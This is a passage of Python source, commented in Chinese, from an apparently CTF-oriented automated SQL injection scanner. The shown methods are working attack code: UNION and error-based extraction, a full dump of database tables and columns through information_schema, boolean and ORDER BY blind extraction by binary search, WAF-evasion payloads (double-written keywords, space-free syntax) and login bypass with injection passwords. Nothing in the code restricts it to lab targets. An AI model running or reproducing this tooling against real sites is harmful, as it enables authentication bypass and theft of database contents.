            """回显位标记探测: 标记真渲染是"列数+模板都对"的唯一正证据, 返回列号或 0。
            报错页直接淘汰(payload 回显里的数字不算), 页面自身数字已按基线差抹掉。"""
            sel = ",".join(str(mark_base + i) for i in range(1, n + 1))
            r = send(base_value + tpl.format(sel=sel))
            if r is None:
                return 0
            text = r.text or ""
            self.ctx.feed(text, where)
            if is_error_page(text):
                return 0
            body_wo_base = text.replace(base_text, "")
            for i in range(1, n + 1):
                if re.search(rf"\b{mark_base + i}\b", body_wo_base):
                    return i
            return 0

        if cols:
            for tpl in union_tpls:
                marker_col = marker_probe(tpl, cols)
                if marker_col:
                    union_tpl = tpl
                    confirm(tpl, cols, marker_col,
                            ",".join(str(mark_base + i) for i in range(1, cols + 1)))
                    break

        if not marker_col:
            # 列数判不出来(cols=0: 站内报错页不可识别/页面不稳定)或判错(模板被过滤)时
            # 的兜底: 直接以正证据定夺——逐列数试标记探测, 只有真列数能让标记落进
            # 响应, 报错页/假列数自然淘汰。有界: 总请求封顶 20 发, 命中即停。
            budget = 20
            for n in [x for x in range(1, 13) if x != cols]:
                if self.ctx.stopped or budget <= 0:
                    break
                for tpl in union_tpls:
                    if budget <= 0:
                        break
                    budget -= 1
                    col = marker_probe(tpl, n)
                    if col:
                        cols, marker_col, union_tpl = n, col, tpl
                        self.log.detail(f"UNION 列数由回显位正证据定出: {cols} ({where})")
                        confirm(tpl, cols, marker_col,
                                ",".join(str(mark_base + i) for i in range(1, cols + 1)))
                        break
                if marker_col:
                    break
        if not marker_col:
            return False

        for e in exprs:
            if self.ctx.stopped:
                return True
            e2 = double_write(e) if is_dw(union_tpl) else e
            sel = ",".join(f"({e2})" if i + 1 == marker_col else str(i + 1)
                           for i in range(cols))
            r = send(base_value + union_tpl.format(sel=sel))
            if r is None:
                continue
            text = r.text or ""
            self.ctx.feed(text, where)
            found = find_flags(text, self.cfg.flag_policy)
            if found:
                for f in found:
                    self.ctx.add_flag(f, f"UNION 提取 {where}")
                self.ctx.add_finding(self.label, "flag",
                                     f"UNION 提取成功: {where}",
                                     payload=base_value + union_tpl.format(sel=sel))
                self.worked_payloads.append((where, base_value + union_tpl.format(sel=sel)))
                return True
            # 记录疑似回显数据(表名列名等)
            frag = re.sub(re.escape(base_text), "", text, count=1).strip()
            if e.startswith("@@") or "version" in e:
                if frag and len(frag) < 400:
                    self.log.detail(f"UNION 回显({e}): {frag[:120]}")

        # 枚举表/列后再 dump 一次
        return self._union_enumerate(send, base_value, where, cols, marker_col, union_tpl)

    def _union_enumerate(self, send: Callable[[str], Optional[requests.Response]],
                         base_value: str, where: str,
                         cols: int, marker_col: int, union_tpl: str) -> bool:
        base_text = ""
        b = send(base_value)
        if b is not None:
            base_text = b.text or ""

        def eval_expr(expr: str) -> str:
            texts = []
            for e2 in dict.fromkeys([expr, double_write(expr)]):
                sel = ",".join(f"({e2})" if i + 1 == marker_col else str(i + 1)
                               for i in range(cols))
                r = send(base_value + union_tpl.format(sel=sel))
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, where)
                texts.append(text.replace(base_text, ""))
                if find_flags(text, self.cfg.flag_policy):
                    return "\n".join(texts)
            return "\n".join(texts)

        return self._schema_walk(eval_expr, f"UNION 提取 {where}")

    def _error_enumerate(self, send: Callable[[str], Optional[requests.Response]],
                         base_value: str, where: str,
                         brk: str = "'") -> bool:
        """报错通道全表遍历: updatexml 回显有长度上限, 按 20 字符分片拼接。"""
        err_base = adapt_quote(ERR_EXTRACT_TPLS, brk)
        tpls = err_base + [double_write(t) for t in err_base]

        def eval_expr(expr: str) -> str:
            out = []
            for pos in range(1, 241, 20):
                chunk = ""
                inner = f"substr(({expr}),{pos},20)"
                for e2 in dict.fromkeys([inner, double_write(inner)]):
                    for tpl in tpls:
                        r = send(base_value + tpl.format(e=e2))
                        if r is None:
                            continue
                        text = r.text or ""
                        self.ctx.feed(text, where)
                        m = re.search(r"~([^~]{0,200})~", text)
                        if m and detect_dbms(text) == "MySQL" and is_error_page(text):
                            chunk = m.group(1)
                            break
                    if chunk:
                        break
                if not chunk or chunk.strip().lower() in ERR_PLACEHOLDERS:
                    break               # 占位串(~zz~ 类)不是数据, 停止拼接
                out.append(chunk)
                if len(chunk) < 20:
                    break
            return "".join(out)

        return self._schema_walk(eval_expr, f"报错提取 {where}")

    def _schema_walk(self, eval_expr: Callable[[str], str], tag: str) -> bool:
        """表/列全量遍历 dump(eval_expr 返回回显文本, 双写已由调用方处理):
        flag 常藏在无语义表名的业务行里(CTF 惯用), 表/列不做关键字筛选,
        仅语义名优先排序; 命中 flag 立即返回。"""
        stop = {"html", "head", "body", "div", "style", "font", "text", "align",
                "center", "color", "width", "height", "background", "padding",
                "margin", "border", "hello", "login", "success", "wrong",
                "error", "syntax", "mysql", "mariadb", "version", "http", "www"}

        def names(txt: str) -> List[str]:
            # 优先取逗号串联段(group_concat 回显形态), 避免 HTML 噪音词混入
            runs = re.findall(
                r"\b[A-Za-z_][A-Za-z0-9_]{1,30}(?:,[A-Za-z_][A-Za-z0-9_]{1,30})+\b",
                txt or "")
            if runs:
                parts = [p for r in runs for p in r.split(",")]
            else:
                parts = [w for w in re.findall(r"\b[A-Za-z_][A-Za-z0-9_]{1,30}\b", txt or "")
                         if w.lower() not in stop]
            return list(dict.fromkeys(parts))

        prio = re.compile(r"flag|key|ctf|user|admin|secret|pass|data|content", re.I)
        tabs = names(eval_expr("(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())"))
        for t in sorted(tabs, key=lambda x: (not prio.search(x), x))[:10]:
            if self.ctx.stopped:
                return False
            cols = names(eval_expr(
                f"(SELECT group_concat(column_name) FROM information_schema.columns"
                f" WHERE table_schema=database() AND table_name=0x{t.encode().hex()})"))
            for c in sorted(cols, key=lambda x: (not prio.search(x), x))[:8]:
                if self.ctx.stopped:
                    return False
                data = eval_expr(f"(SELECT group_concat({c}) FROM {t})")
                fl = find_flags(data, self.cfg.flag_policy)
                if fl:
                    for f in fl:
                        self.ctx.add_flag(f, f"SQLi {tag}")
                    self.ctx.add_finding(
                        self.label, "flag",
                        f"全表遍历提取: {tag} 表 {t} 列 {c}",
                        evidence=data.strip()[:160])
                    self.log.ok(f"全表遍历命中: {t}.{c} → {fl[0]}")
                    return True
        return False

    @staticmethod
    def _nospace_oracle(send: Callable[[str], Optional[requests.Response]],
                        base_text: str) -> Optional[str]:
        """无空格 oracle 模板筛选: 真/假响应不同 + 至少一侧贴基线 + 载荷未回显。

        三个条件缺一不可——只看"真≠假"时, 任何把参数值回显进页面的端点
        (搜索框/文件预览)都会因回显内容不同而恒真, 凭空确认出注入。"""
        for tpl in NOSPACE_ORACLES:
            t = send(tpl.format(cond="1=1"))
            f = send(tpl.format(cond="1=2"))
            if t is None or f is None:
                continue
            tt, ft = t.text or "", f.text or ""
            if tt == ft:
                continue
            if tt != base_text and ft != base_text:
                continue    # 两侧都偏离基线: 回显/噪声页, 不是 oracle
            if payload_echoed(tpl.format(cond="1=1"), tt) or \
                    payload_echoed(tpl.format(cond="1=2"), ft):
                continue    # 载荷原样进响应: 参数只被回显, 未参与求值
            return tpl
        return None

    def _nospace_blind(self, send: Callable[[str], Optional[requests.Response]],
                       where: str, base_text: str = "", tpl: str = "",
                       announced: bool = False, hint_text: str = "") -> bool:
        """无空格布尔盲注: 括号代空格 + if(cond,1,2) 作行选择(数字上下文)。

        空格/注释/引号全被滤、又没有报错回显(_nospace_extract 走不通)时的
        通道: 题面常直说表名列名, 页面挖的标识符优先构 (select(col)from(tab))。
        tpl 已由 3.5 探测确认时直接复用(announced=True 免重复上报 finding)。

        base_text 是"基线请求的响应文本"(oracle 防噪贴基线判据用);
        hint_text 是"题面提示文本"(挖 flag 系标识符构表达式用)。
        两者语义不同——基线响应通常是普通页面, 表名列名常在题面描述里。"""
        tpl = tpl or self._nospace_oracle(send, base_text)
        if not tpl:
            return False
        if not announced:
            self.log.ok(f"无空格布尔盲注通道可用({tpl}): {where}")
            self.ctx.add_finding(
                self.label, "sqli",
                f"无空格布尔盲注通道: {where}", payload=tpl.format(cond="1=1"))
        return self._blind_extract(send, "", where, tpl,
                                   self._nospace_exprs(hint_text or base_text))

    def _nospace_exprs(self, base_text: str = "") -> List[str]:
        """无空格 flag 候选: 页面挖的 flag 系标识符构列×表对, 通用默认兜底。"""
        prio = re.compile(r"flag|f1ag|key|ctf|secret", re.I)
        idents = [w for w in mine_identifiers(base_text or "") if prio.search(w)]
        out: List[str] = []
        if idents:
            for col in idents[:3]:
                for tab in idents[:3]:
                    out.append(f"(select({col})from({tab}))")
        out += ["(select(flag)from(flag))",
                "(select(group_concat(flag))from(flag))",
                "(select(group_concat(flag))from(flags))",
                "(select(flag)from(f1ag))"]
        return list(dict.fromkeys(out))[:6]

    def _nospace_extract(self, send: Callable[[str], Optional[requests.Response]],
                         base_value: str, where: str) -> bool:
        """无空格/无比较符通道(拦截型 WAF 兜底): WAF 拦全部空白字节、=、>、<、*、+
        时常规载荷全灭。语法等价替换: xor(...)/-(...) 连接表达式; select(x)from(t)
        where(...) 括号代空格; not(strcmp(a,b)) 代 a=b; right(left(s,n),k) 分片代 substr。"""

        def extract(expr: str) -> str:
            """无空格取值表达式 → updatexml/extractvalue 回显。
            先问 length, 再按精确窗口 right(left(s,末位),片长) 分片:
            直接按 20 递增开窗时, 尾片 right(left(s,n),20) 取的是"最后 20 字符"
            而非"第 n-19 位起", 全长小于 n 时会与前片重叠错拼。"""
            def ask(e: str) -> str:
                for tpl in NOSPACE_ERR_TPLS:
                    r = send(base_value + tpl.format(e=e))
                    if r is None:
                        continue
                    text = r.text or ""
                    self.ctx.feed(text, where)
                    m = re.search(r"~([^~]{0,200})~", text)
                    if m and is_error_page(text) and \
                            m.group(1).strip().lower() not in ERR_PLACEHOLDERS:
                        return m.group(1)
                return ""

            lm = ask(f"length({expr})")
            if not lm.isdigit():
                return ""
            total = int(lm)
            out = []
            for start in range(1, total + 1, 20):
                k = min(20, total - start + 1)
                chunk = ask(f"right(left({expr},{start + k - 1}),{k})")
                out.append(chunk)
                if len(chunk) < k:
                    break
            return "".join(out)

        def names(txt: str) -> List[str]:
            runs = re.findall(
                r"\b[A-Za-z_][A-Za-z0-9_]{1,30}(?:,[A-Za-z_][A-Za-z0-9_]{1,30})+\b",
                txt or "")
            if runs:
                parts = [p for r in runs for p in r.split(",")]
            else:
                parts = re.findall(r"\b[A-Za-z_][A-Za-z0-9_]{1,30}\b", txt or "")
            return list(dict.fromkeys(parts))

        if not extract("database()"):
            return False                    # 通道不通(无报错回显/表达式被拦)
        self.log.detail(f"无空格通道可用: {where}")

        prio = re.compile(r"flag|key|ctf|user|admin|secret|pass|data|content", re.I)
        tabs = names(extract(
            "(select(group_concat(table_name))from(information_schema.tables)"
            "where(not(strcmp(table_schema,database()))))"))
        for t in sorted(tabs, key=lambda x: (not prio.search(x), x))[:8]:
            if self.ctx.stopped:
                return False
            lit = f"0x{t.encode().hex()}"
            cols = names(extract(
                "(select(group_concat(column_name))from(information_schema.columns)"
                f"where(not(strcmp(table_name,{lit}))))"))
            for c in sorted(cols, key=lambda x: (not prio.search(x), x))[:8]:
                if self.ctx.stopped:
                    return False
                data = extract(f"(select(group_concat({c}))from({t}))")
                fl = find_flags(data, self.cfg.flag_policy)
                if fl:
                    for f in fl:
                        self.ctx.add_flag(f, f"SQLi 无空格提取 {where}")
                    self.ctx.add_finding(
                        self.label, "flag",
                        f"无空格通道全表遍历: {where} 表 {t} 列 {c}",
                        payload=base_value + NOSPACE_ERR_TPLS[0].format(
                            e=f"(select(group_concat({c}))from({t}))"),
                        evidence=data.strip()[:160])
                    self.log.ok(f"无空格通道命中: {t}.{c} → {fl[0]}")
                    return True
        return False

    def _blind_extract(self, send: Callable[[str], Optional[requests.Response]],
                       base_value: str, where: str,
                       oracle_tpl: str, exprs: List[str]) -> bool:
        """布尔盲注二分提取(限长, 控制请求量)。返回是否提取到 flag。"""

        def ask(cond: str):
            """真/假各问一次; 请求失败重试, 返回 None 表示始终失败。
            oracle 为双写形式时, 条件里的关键字/嵌套子串一并走私。"""
            if is_dw(oracle_tpl):
                cond = double_write(cond)
            for _ in range(3):
                t = send(base_value + oracle_tpl.format(cond=cond))
                f = send(base_value + oracle_tpl.format(cond="1=2"))
                if t is not None and f is not None:
                    return resp_diff(t, f)
                time.sleep(0.15)
            return None

        def oracle(cond: str) -> bool:
            r = ask(cond)
            if r is False:
                r2 = ask(cond)      # 否定结论复核一次, 防单次抖动提前截断提取
                if r2 is not None:
                    r = r2
            return r is True

        # 稳定性预检: 同一请求两次响应必须一致, 否则页面有随机噪音, 盲注不可靠;
        # 单次请求失败(抖动)不算噪音, 重试后再判
        probe_a = probe_b = None
        for _ in range(3):
            probe_a = send(base_value + oracle_tpl.format(cond="1=1"))
            probe_b = send(base_value + oracle_tpl.format(cond="1=1"))
            if probe_a is not None and probe_b is not None:
                break
        if probe_a is None or probe_b is None:
            self.log.warn(f"请求连续失败, 跳过布尔盲注提取: {where}")
            return False
        if resp_diff(probe_a, probe_b):
            self.log.warn(f"页面响应不稳定(含随机内容), 跳过布尔盲注提取: {where}")
            return False

        # @@version 等非 flag 表达式不进盲注: 逐字符爆破上千请求只为看版本号
        # 不值当(报错/回显通道一发就能看), 盲注只打 flag 候选表达式。
        tag = where.split("参数")[-1].strip() if "参数" in where else where[-24:]

        def extract_blind(e: str) -> str:
            """盲注逐字符提取一个表达式; 跨注入点共享缓存(多点并行同一表达式
            各爆破一遍是纯浪费, 也是进度行交错重复的根源)。"""
            if e in self.ctx.blind_cache:
                self.log.detail(f"盲注缓存命中 [{tag}]: {e[:40]}")
                return self.ctx.blind_cache[e]
            # 长度二分(上限 80; 带复核: 单次误判会把长度虚高, 尾部挤出乱码字符)
            if not oracle(f"LENGTH({e})>=1"):
                return ""
            lo, hi = 1, 79
            while lo < hi:
                mid = (lo + hi + 1) // 2
                if oracle(f"LENGTH({e})>={mid}"):
                    lo = mid
                else:
                    hi = mid - 1
            length = lo
            if (not oracle(f"LENGTH({e})>={length}")
                    or oracle(f"LENGTH({e})>={length + 1}")):
                self.log.detail(f"盲注长度复核不一致, 跳过 [{tag}]: {e[:40]}")
                return ""
            self.log.detail(f"盲注: 表达式长度 {length} [{tag}] ({e[:40]})")
            out = ""
            for pos in range(1, length + 1):
                if self.ctx.stopped:
                    break
                lo, hi = 32, 126
                while lo <= hi:
                    mid = (lo + hi) // 2
                    # ASCII/SUBSTR 而非 ORD/MID: 同为 MySQL 标准函数,
                    # 且不含 or 子串(ORD 含 OR 会被关键字过滤器拦掉)
                    if oracle(f"ASCII(SUBSTR({e},{pos},1))>{mid}"):
                        lo = mid + 1
                    else:
                        hi = mid - 1
                out += chr(hi + 1)
                self.log.detail(f"  [{tag} {pos}/{length}] {out}")
            if out:
                self.ctx.blind_cache[e] = out
            return out

        def harvest(out: str, src: str) -> bool:
            fl = find_flags(out, self.cfg.flag_policy)
            for f in fl:
                self.ctx.add_flag(f, f"SQLi 盲注 {where}")
            if fl:
                self.log.ok(f"盲注提取命中 [{tag}]: {fl[0]}")
                self.ctx.add_finding(
                    self.label, "flag", f"布尔盲注提取: {where} ({src})",
                    payload=oracle_tpl.format(cond=f"ORD(MID({src},1,1))>64"),
                    evidence=out[:200])
            return bool(fl)

        prio = re.compile(r"flag|key|ctf|user|admin|secret|pass|data|content", re.I)

        def names(txt: str) -> List[str]:
            runs = re.findall(
                r"\b[A-Za-z_][A-Za-z0-9_]{1,30}(?:,[A-Za-z_][A-Za-z0-9_]{1,30})+\b",
                txt or "")
            if runs:
                parts = [p for r in runs for p in r.split(",")]
            else:
                parts = re.findall(r"\b[A-Za-z_][A-Za-z0-9_]{1,30}\b", txt or "")
            return list(dict.fromkeys(parts))

        with self.ctx.blind_lock:
            for e in [x for x in exprs[:5] if not x.startswith("@@")]:
                if self.ctx.stopped:
                    return False
                out = extract_blind(e)
                if not out:
                    continue
                self.log.ok(f"盲注提取结果 [{tag}]: {out}")
                worked = oracle_tpl.format(cond=f"ORD(MID({e},1,1))>64")
                self.worked_payloads.append((where, worked))
                self.ctx.add_finding(
                    self.label, "data", f"布尔盲注提取: {where}",
                    payload=worked, evidence=out[:200])
                if harvest(out, e):
                    return True

            # 全表遍历兜底: flag 常藏在无语义表名的业务行里(CTF 惯用),
            # 命名表落空后盲注走 表→列→值 三段爆破
            if self.ctx.stopped:
                return False
            tabs = names(extract_blind(
                "(SELECT GROUP_CONCAT(TABLE_NAME) FROM INFORMATION_SCHEMA.TABLES"
                " WHERE TABLE_SCHEMA=DATABASE())"))
            for t in sorted(tabs, key=lambda x: (not prio.search(x), x))[:8]:
                if self.ctx.stopped:
                    return False
                cols = names(extract_blind(
                    f"(SELECT GROUP_CONCAT(COLUMN_NAME) FROM INFORMATION_SCHEMA.COLUMNS"
                    f" WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME=0x{t.encode().hex()})"))
                for c in sorted(cols, key=lambda x: (not prio.search(x), x))[:8]:
                    if self.ctx.stopped:
                        return False
                    data = extract_blind(f"(SELECT GROUP_CONCAT({c}) FROM {t})")
                    if data and harvest(data, f"{t}.{c}"):
                        return True
        return False

    # ---------- 排序盲注(符号被过滤时的兜底) ----------
    def _sort_extract(self, send: Callable[[str], Optional[requests.Response]],
                      base_value: str, where: str) -> None:
        """union 注入一行字符串 + order by 1: 应用只消费排序后的第一行,
        于是"猜串 < 真串"时浮出猜测行, ">=" 时浮出应用自己的行 →
        响应两类之差就是字符串比较 oracle, 二分逐字符爆破真串(常是文件路径)。
        适用: = < > ( ) 等符号被过滤、无回显的下载/读取类注入点。

        两个关键点:
        1) 两类响应按"类"比而非全文比——猜测行会把猜串渲染进页面, 每次
           猜测的响应都不同; 先把各自的猜串从响应里抹掉再归一化(哨兵串
           不会出现在真实页面, 抹除安全)。
        2) 取字符的比较串都带 \\x7f 尾哨兵: "out+c+\\x7f < 真串" ⟺ c < 真串
           当前位(不带哨兵时, 等前缀/末位字符会差一位); 完成判定用
           "out+\\x01 < 真串"是否仍成立——成立即还没提完, 否则 out 已是全串。"""
        shapes = [" union select 0x{} order by 1",
                  "' union select 0x{} order by 1",
                  " ununionion seselectlect 0x{} oorrder by 1",
                  "' ununionion seselectlect 0x{} oorrder by 1"]
        cs = "".join(chr(i) for i in range(0x20, 0x7f))   # 可打印 ASCII 全集
        lo_sent, hi_sent = "\x01", "\x7f"   # 尾哨兵: 小于/大于一切可打印字符

        for shape in shapes:
            def q(guess: str, shape=shape):
                r = send(base_value + shape.format(guess.encode().hex()))
                if r is None:
                    r = send(base_value + shape.format(guess.encode().hex()))
                return r

            def canon(resp, guess: str) -> Optional[str]:
                """响应归一化: 抹掉渲染进去的猜串, 使同类响应可比。"""
                return (resp.text or "").replace(guess, "") if resp is not None else None

            ref_lo = q(lo_sent * 5)             # 极小串: 猜测行浮出
            ref_hi = q(hi_sent * 16)            # 极大串: 应用行浮出
            if ref_lo is None or ref_hi is None:
                continue
            cls_lo = canon(ref_lo, lo_sent * 5)
            cls_hi = canon(ref_hi, hi_sent * 16)
            if cls_lo == cls_hi:
                continue                        # 两类响应无差异 → 该形态不适用

            def is_lo(guess: str) -> bool:
                """guess < 真串 → 猜测行浮出(响应落在极小串那一类)。"""
                r = q(guess)
                return r is not None and canon(r, guess) == cls_lo

            out = ""
            while len(out) < 80:
                if not is_lo(out + lo_sent):
                    break                       # out+\x01 不再小于真串 → 已提完
                # 二分找最小的 c 使 out+c+hi_sent 不再小于真串 ⟹ c == 真串当前位
                lo_i, hi_i, found = 0, len(cs) - 1, -1
                while lo_i <= hi_i:
                    mid = (lo_i + hi_i) // 2
                    if is_lo(out + cs[mid] + hi_sent):
                        lo_i = mid + 1          # c 仍小于真串当前位
                    else:
                        found = mid
                        hi_i = mid - 1
                if found < 0:
                    break                       # 真串字符超出字符集, 停
                out += cs[found]
                self.log.detail(f"排序盲注 [{len(out)}] {out}")
            if out:
                self.log.ok(f"排序盲注提取(原查询首列): {out}")
                self.worked_payloads.append(
                    (where, base_value + shape.format(out.encode().hex())))
                self.ctx.add_finding(
                    self.label, "data",
                    f"排序盲注提取首列值: {where}",
                    payload=base_value + shape.format(out.encode().hex()),
                    evidence=out[:200])
                for f in find_flags(out, self.cfg.flag_policy):
                    self.ctx.add_flag(f, f"SQLi 排序盲注 {where}")
                return

    # ---------- 登录口万能密码 ----------
    def _auth_bypass(self, form: Form) -> None:
        action = urljoin(form.page_url or self.cfg.url, form.action or "")
        fields = form.fields
        user_keys = [k for k in fields if re.search(r"user|login|name|mail|account", k, re.I)]
        pass_keys = [k for k in fields if re.search(r"pass|pwd|secret|key", k, re.I)]
        if not user_keys and not pass_keys:
            return
        self.log.info(f"登录口万能密码测试: {action} 字段={user_keys + pass_keys}")
        baseline_data = dict(fields)
        base_r = self._send_form(form, baseline_data)

        # 双写形式一并尝试(str_replace 删词过滤的登录口)
        pays_all = AUTH_PAYLOADS + [double_write(p) for p in AUTH_PAYLOADS[:8]]
        for key in (user_keys + pass_keys)[:2]:
            for pay in pays_all:
                if self.ctx.stopped:
                    return
                data = dict(fields)
                data[key] = pay
                r = self._send_form(form, data)
                if r is None:
                    continue
                text = r.text or ""
                self.ctx.feed(text, f"登录 {action} {key}")
                # 响应里出现 flag 就是金标准, 不再看措辞启发式
                if find_flags(text, self.cfg.flag_policy):
                    self.injected = True
                    self.log.ok(f"万能密码绕过成功(响应含 flag): {key}={pay}")
                    self.ctx.add_finding(
                        self.label, "bypass",
                        f"登录万能密码绕过: {action} 字段 {key}",
                        payload=pay, evidence=text.strip()[:160])
                    self.worked_payloads.append((f"{action} {key}", pay))
                    return
                low = text.lower()
                success = (
                    find_flags(text, self.cfg.flag_policy)
                    or bool(r.history)      # 登录成功常 302 跳后台; requests 已跟随, 看 history
                    or any(w in low for w in ("welcome", "success", "logout", "dashboard",
                                              "congrat", "登录成功", "管理", "后台"))
                ) and not any(w in low for w in ("login failed", "incorrect", "password error",
                                                 "登录失败", "用户名或密码"))
                if success and resp_diff(r, base_r):
                    self.injected = True
                    self.log.ok(f"万能密码绕过成功: {key}={pay}")
                    self.ctx.add_finding(
                        self.label, "bypass",
                        f"登录万能密码绕过: {action} 字段 {key}",
                        payload=pay, evidence=text.strip()[:160])
                    self.worked_payloads.append((f"{action} {key}", pay))
                    for f in find_flags(text, self.cfg.flag_policy):
                        self.ctx.add_flag(f, f"登录绕过 {action}")
                    return

    # ---------- v2 probe: 轻量通道判定 ----------
    def probe(self) -> List[Verdict]:
        """每注入点 ≤6 发: 基线 + 2 报错后缀 + 1 组布尔差分。
        只覆盖报错/布尔通道; 时间盲注/无空格/堆叠/登录万能密码 deep 才打,
        probe 全死 ≠ 无注入(note 里说明), agent 可 skip_probe 强制深挖。"""
        gets, forms = self._discover()
        jobs: List[Tuple] = []
        # 真实参数点优先(带查询串的 GET), 字典兜底点靠后; 限 8 点控请求量
        for param, sample, base_value in gets:
            if "?" in urlparse(sample).query:
                jobs.append((
                    lambda v, p=param, s=sample: self._send_get(s, p, v),
                    base_value, f"GET {sample} 参数 {param}"))
        for form in forms:
            for fn in list(form.fields):
                jobs.append((
                    lambda v, f=form, fn=fn: self._send_post(f, fn, v),
                    form.fields.get(fn) or "1",
                    f"{(form.method or 'GET').upper()} {urljoin(form.page_url or self.cfg.url, form.action or '')} 参数 {fn}",
                ))
        for param, sample, base_value in gets:      # 兜底点(id/name/...)垫底
            if not any(j[2] == f"GET {sample} 参数 {param}" for j in jobs):
                jobs.append((
                    lambda v, p=param, s=sample: self._send_get(s, p, v),
                    base_value, f"GET {sample} 参数 {param}"))
        verdicts = []
        for send, base_value, where in jobs[:8]:
            if self.ctx.stopped or self.ctx.http.cancel_event.is_set():
                break
            verdicts.append(self._probe_channel(send, base_value, where))
        return verdicts

    def _probe_channel(self, send: Callable[[str], Optional[requests.Response]],
                       base_value: str, where: str) -> Verdict:
        base = send(base_value)
        if base is None:
            base = send(base_value)
        if base is None:
            return Verdict(self.name, where, "reach", False, "", "基线请求失败")
        self.ctx.feed(base.text or "", where)
        base_text = base.text or ""
        for suf in ("'", "\""):
            r = send(base_value + suf)
            if r is None:
                continue
            self.ctx.feed(r.text or "", where)
            d = detect_dbms(r.text or "")
            if d and detect_dbms(base_text) != d:
                return Verdict(self.name, where, f"error/{d}", True,
                               (r.text or "").strip()[:120],
                               f"报错指纹确认, payload={base_value + suf}")
        tpl = BOOL_TPLS[0]
        t = send(base_value + tpl.format(cond="1=1"))
        f = send(base_value + tpl.format(cond="1=2"))
        if t is not None and f is not None:
            self.ctx.feed(t.text or "", where)
            self.ctx.feed(f.text or "", where)
            tt, ft = t.text or "", f.text or ""
            if tt != ft and (tt == base_text or ft == base_text):
                return Verdict(self.name, where, "bool-oracle", True,
                               "真/假响应分叉且一侧贴基线",
                               f"布尔 oracle 模板: {tpl[:50]}")
        return Verdict(self.name, where, "", False, "",
                       "probe 未命中(报错/布尔); 时间/无空格/堆叠通道仅 deep 覆盖")

    # ---------- 主流程 ----------
    def run(self) -> None:
        self.deep(None)

    def deep(self, points: Optional[List[str]] = None) -> None:
        gets, forms = self._discover()
        if points:
            gets = [g for g in gets
                    if point_match(points, f"GET {g[1]} 参数 {g[0]}")]
            forms = [f for f in forms
                     if point_match(points, urljoin(f.page_url or self.cfg.url,
                                                    f.action or ""))]
        self.log.info(f"注入点发现: GET 参数 {len(gets)} 个, 表单 {len(forms)} 个"
                      + (f" (定点过滤: {points})" if points else ""))

        # 登录口优先(万能密码)
        for form in forms:
            if self.ctx.stopped:
                return
            if any(re.search(r"pass|pwd", k, re.I) for k in form.fields):
                self._auth_bypass(form)

        # 登录型表单: 密码字段空默认值换成固定密码, 让 UNION 构造行
        # (密码列=md5(该密码)) 与随请求同发的 pw 字段对上
        for form in forms:
            for k in list(form.fields):
                if re.search(r"pass|pwd|psw|pin|^pw$|^pw", k, re.I) and not form.fields.get(k):
                    form.fields[k] = LOGIN_PW

        # 各注入点相互独立, 并行探测
        jobs: List[Tuple] = []
        for form in forms:
            for field_name in list(form.fields):
                jobs.append((
                    lambda v, f=form, fn=field_name: self._send_post(f, fn, v),
                    form.fields.get(field_name) or "1",
                    f"{(form.method or 'GET').upper()} {urljoin(form.page_url or self.cfg.url, form.action or '')} 参数 {field_name}",
                ))
        for param, sample, base_value in gets:
            jobs.append((
                lambda v, p=param, s=sample: self._send_get(s, p, v),
                base_value,
                f"GET {sample} 参数 {param}",
            ))

        total = len(jobs)
        self.log.info(f"SQLi 探测: {total} 个注入点并行排队")
        done = [0]
        lock = threading.Lock()

        def job(item) -> None:
            send, base_value, where = item
            try:
                if not self.ctx.stopped:
                    self.log.detail(f"SQLi 探测: {where}")
                    self._probe_point(send, base_value, where)
            except Exception as e:                      # 单点异常不拖垮整批
                self.log.detail(f"SQLi 探测异常 {where}: {e}")
            finally:
                with lock:
                    done[0] += 1
                    n = done[0]
                if n % 5 == 0 or n == total:
                    self.log.info(f"SQLi 进度: {n}/{total}")

        with ThreadPoolExecutor(max_workers=min(self.cfg.threads, 4)) as ex:
            list(ex.map(job, jobs))

        if self.injected and not self.ctx.flags:
            self._print_manual_hint()

    def _print_manual_hint(self) -> None:
        self.log.warn("注入已确认但未自动提取到 flag, 以下 payload 可手工继续:")
        for where, payload in self.worked_payloads[:6]:
            self.log.warn(f"{where}\n      payload: {payload}")
        for where, payload in self.worked_payloads[:2]:
            url = re.sub(r"^(GET|POST)\s+", "", where.split("参数")[0].strip())
            if where.startswith("GET"):
                self.log.warn(f'      sqlmap: sqlmap -u "{url}" '
                              f'--batch --dbs --random-agent')
            else:
                self.log.warn(f'      sqlmap: sqlmap -u "{url}" '
                              f'--data="..." --batch --dbs --random-agent')
